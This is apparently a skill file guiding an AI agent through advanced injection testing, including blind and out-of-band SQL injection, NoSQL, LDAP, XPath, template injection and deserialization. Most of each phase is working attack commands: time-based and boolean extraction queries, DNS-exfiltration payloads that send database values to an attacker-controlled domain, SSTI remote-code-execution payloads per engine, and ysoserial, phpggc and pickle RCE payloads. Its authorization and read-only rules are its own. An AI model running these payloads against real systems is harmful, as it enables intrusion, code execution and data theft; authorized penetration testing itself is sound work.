---
name: injection-advanced
description: Advanced injection - blind and out-of-band SQLi (DNS exfil), NoSQLi, LDAPi, XPathi, template injection per engine, deserialization attacks (Java/PHP/Python).
---

# Advanced Injection

Advanced injection classes: blind/OOB SQLi, NoSQL, LDAP, XPath, template engines, and deserialization. Build on [web-exploit](../web-exploit/SKILL.md) for basic SQLi/XSS.

---

## Scope & Authorization reminder

| Rule | Detail |
|---|---|
| Authorized targets only | Only in-scope hosts and endpoints. |
| No destructive payloads | No `DROP`, no `DELETE`, no file writes that destroy data. Use read-only payloads. |
| Deserialization | Never execute a payload that modifies the filesystem or spawns a persistent process unless explicitly authorized. Use harmless PoCs (e.g. `id`, `touch /tmp/pwn` if authorized). |
| OOB infra | Out-of-band exfil requires your own controlled host (VPS + DNS server, or Burp Collaborator, or a public DNS log service). Do not use third-party DNS logs with sensitive data. |
| Rate limits | Keep low-rate; deserialization and blind SQLi can be slow but should not DoS. |
| Log everything | Every payload, response, and OOB callback recorded. |

---

## Roadmap

```
Phase 0 Detect injection surface
  → Phase 1 Blind / time-based SQLi
  → Phase 2 Out-of-band SQLi (DNS exfil)
  → Phase 3 NoSQLi
  → Phase 4 LDAPi
  → Phase 5 XPathi
  → Phase 6 Template injection (per engine)
  → Phase 7 Deserialization (Java/PHP/Python)
  → Phase 8 Verify + evidence
```

---

## Phase 1 — Blind / time-based SQLi

When error-based/UNION doesn't work, use boolean or timing oracles:

```bash
# Boolean: compare response length for TRUE/FALSE
curl -sG "http://target/item" --data-urlencode "id=1 AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'" -o /tmp/t.html -w "%{size_download}\n"
# Time-based: works even without response differences
curl -sG "http://target/item" --data-urlencode "id=1 AND IF((SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a', SLEEP(5), 0)-- -" -w "\ntime:%{time_total}\n"

# sqlmap automation (read-only techniques only)
sqlmap -u "http://target/item?id=1" --batch --technique=B --threads=2 --risk=1 --level=2 -o
```

Keep thread count low for time-based; otherwise you'll pollute timings.

---

## Phase 2 — Out-of-band SQLi (DNS exfil)

Requires a controlled DNS domain or Collaborator-like endpoint.

```bash
# Setup: your own DNS logger (e.g. your domain + dnsmasq, or Burp Collaborator, or dnslog.cn for quick tests)
# Payload (MySQL):
# 1 UNION SELECT LOAD_FILE(CONCAT('\\\\', (SELECT user), '.yourdomain.com\\x'))-- -
# Payload (MSSQL):
# 1; EXEC master..xp_dirtree '\\'+(SELECT user)+'.yourdomain.com\\x'-- -
# Payload (Oracle):
# SELECT UTL_HTTP.REQUEST('http://'||(SELECT user)||'.yourdomain.com') FROM dual-- -

# Check your DNS logs for the exfil callback
# Use dnslog.cn or your own ns server; the subdomain carries the data
```

Confirm: a DNS query arriving on your controlled DNS server containing the extracted value. Record the callback.

---

## Phase 3 — NoSQLi

MongoDB-style injection (most common):

```bash
# Detect: try injecting a query operator
curl -s -X POST "http://target/login" -H "Content-Type: application/json" \
  -d '{"username": {"$ne": null}, "password": {"$ne": null}}' | head -10
# Auth bypass with $regex
curl -s -X POST "http://target/login" -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$regex": "^a"}}' | head -10
# Char-by-char extraction via $regex
for c in a b c d e f g h; do
  resp=$(curl -s -X POST "http://target/login" -H "Content-Type: application/json" \
    -d "{\"username\": \"admin\", \"password\": {\"\$regex\": \"^$c\"}}")
  [ condition-on-response ] && echo "starts with $c"
done
```

Also try URL-encoded (`?username[$ne]=null`) and array-based (`username[]=x`) variants for older stacks.

---

## Phase 4 — LDAPi

```bash
# Detection: inject LDAP metacharacters
curl -s "http://target/search?q=*" | head -10
curl -sG "http://target/login" --data-urlencode "user=*)(uid=*))(|(uid=*" --data-urlencode "pass=x" | head -10
# Auth bypass
curl -sG "http://target/login" --data-urlencode "user=admin)(&" --data-urlencode "pass=*)" | head -10
# Blind: use the response difference to extract characters
curl -sG "http://target/search" --data-urlencode "q=*)(cn=a*)" | head -5
```

---

## Phase 5 — XPathi

```bash
# Detection: break the XPath query
curl -sG "http://target/users" --data-urlencode "id=' or '1'='1" | head -10
# Extract via boolean
curl -sG "http://target/users" --data-urlencode "id=' or substring(name,1,1)='a' or '" | head -5
```

---

## Phase 6 — Template injection (per engine)

### 6.1 Detection: fingerprint the engine

```bash
curl -s "http://target/?name={{7*7}}" | grep -o "49"        # Jinja2, Twig, Smarty
curl -s "http://target/?name=${7*7}"  | grep -o "49"        # Velocity, FreeMarker, Thymeleaf
curl -s "http://target/?name=<%= 7*7 %>" | grep -o "49"     # ERB, EJS
curl -s "http://target/?name=#{7*7}"  | grep -o "49"        # Ruby
```

If `{{7*7}}` renders as `49`, the engine evaluates expressions — SSTI confirmed.

### 6.2 Payloads by engine (harmless PoC only)

| Engine | RCE PoC (read-only `id`) |
|---|---|
| Jinja2 (Python) | `{{ c.__init__.__globals__['os'].popen('id').read() }}` (with `{{ self.__init__.__globals__.__builtins__ }}` variants) |
| Twig (PHP) | `{{ ['id']|filter('system') }}` or `{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}` |
| Velocity (Java) | `#set($x=7*7)$x` then classloader-based RCE |
| FreeMarker (Java) | `<#assign x="id"?exec>` or ` freemarker.template.utility.Execute` |
| Thymeleaf (Java) | `__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x` |
| Smarty (PHP) | `{Smarty_Internal_Write_File::writeFile(..., 'id', $smarty)}` |
| ERB (Ruby) | `<%= system("id") %>` |
| Mako (Python) | `${__import__("os").popen("id").read()}` |

---

## Phase 7 — Deserialization

### 7.1 Detect: where does serialized data appear?

- Java: `rO0AB...` (base64-encoded `java.io.Serializable`), `Acceptor` cookies, `JSESSIONID` variants, `Viewstate` (actually .NET).
- PHP: `O:N:"ClassName":...` patterns in cookies, POST bodies.
- Python: base64 of pickle (`gASV...` in many stacks), `R00`, marshaled data.
- .NET: `AAEAAAD/` base64 prefix, `__VIEWSTATE`.

### 7.2 Java (ysoserial patterns)

```bash
# Generate a payload (harmless — prints output, no destructive command)
java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w0 > payload.b64
# Inject: often in a cookie, POST body, or RMI/Hessian endpoint
curl -s -H "Cookie: JSESSIONID=<payload>" "http://target/" | head -10
# Or in a serialized POST body
curl -s -X POST --data-binary @payload.bin -H "Content-Type: application/x-java-serialized-object" \
  "http://target/endpoint" | head -10
```

Try multiple gadget chains: `CommonsCollections1-7`, `CommonsBeanutils1`, `Groovy1`, `Spring1/2`, `Hibernate1`. The working chain tells you the classpath.

### 7.3 PHP

```bash
# Craft a POP chain with phpggc (use a harmless gadget like a file read)
phpggc -l                    # list gadget chains
phpggc Laravel/RCE1 'id' | base64 -w0
# Inject via cookie or POST body where serialized data is expected
curl -s -H "Cookie: laravel_session=<payload>" "http://target/" | head -10
```

### 7.4 Python (pickle)

```bash
# Pickle RCE payload (harmless: run `id`)
python3 -c "import pickle,base64,os;class P(object):def __reduce__(self):return (os.popen,('id',));print(base64.b64encode(pickle.dumps(P())).decode())"
# Inject into a pickle-accepting cookie/param
curl -s -H "Cookie: session=<pickle-b64>" "http://target/" | head -10
```

### 7.5 .NET ViewState

```bash
# If machineKey is leaked or predictable, forge a viewstate
ysoserial.net  # or ViewState plugin in Burp; use a read-only gadget
```

---

## Phase 8 — Verify & evidence

| Finding | Minimum evidence |
|---|---|
| Blind SQLi | Boolean/timing diff with captured requests; extracted data (1–3 chars or rows only) |
| OOB SQLi | DNS callback log showing data in subdomain; payload used |
| NoSQLi | Bypassed auth request + response showing logged-in state |
| LDAPi/XPathi | Injection string + response difference |
| SSTI | Rendered arithmetic (49) or safe command output |
| Deserialization | Payload + server response showing code execution (`id` output) |

Save all requests/responses; mask any sensitive data.

---

## Common failures

| Failure | Fix / alternative |
|---|---|
| Blind SQLi too slow | Use DNS/OOB exfil instead of char-by-char; use sqlmap with `--technique=T` and low threads |
| OOB blocked by egress | Try DNS-over-HTTPS, ICMP exfil, or pivot to boolean/time-based |
| NoSQLi operators stripped | Try URL encoding (`%24ne`), array syntax (`[]`), or check for a NoSQL driver version with different syntax |
| LDAPi returns nothing | Try `*` alone, `)(` injection, `)(cn=*)` — depends on the filter construction; enumerate attributes via blind |
| SSTI sandbox blocks RCE | Read-only payloads (config dump, file read) often still work; report as SSTI even if RCE is sandboxed |
| ysoserial chain doesn't work | Check the exact Java version and library; try different chains (`CommonsCollections4/5/6`, `Spring`, `Hibernate`); some require a specific `JRE` version |
| Pickle deserialization rejected | Check if the app uses `restrictedpickle`, `ujson`, or a custom safe unpickler; report as patched if so |
| Deserialization not detected | Look for endpoints accepting binary/base64 POST bodies, unusual Content-Types (`application/x-java-serialized-object`), or RMI/Hessian endpoints |
| Stuck ≥ 3 attempts | Stop, switch to a different injection class; report the block |

---

## Definition of done

- [ ] Injection surface classified (which classes present).
- [ ] At least one advanced injection confirmed with evidence (not just theory).
- [ ] No destructive payloads fired; all data reads limited to proof.
- [ ] OOB infrastructure used only if controlled by you; no third-party logs with sensitive data.
- [ ] Evidence and PoC steps saved.
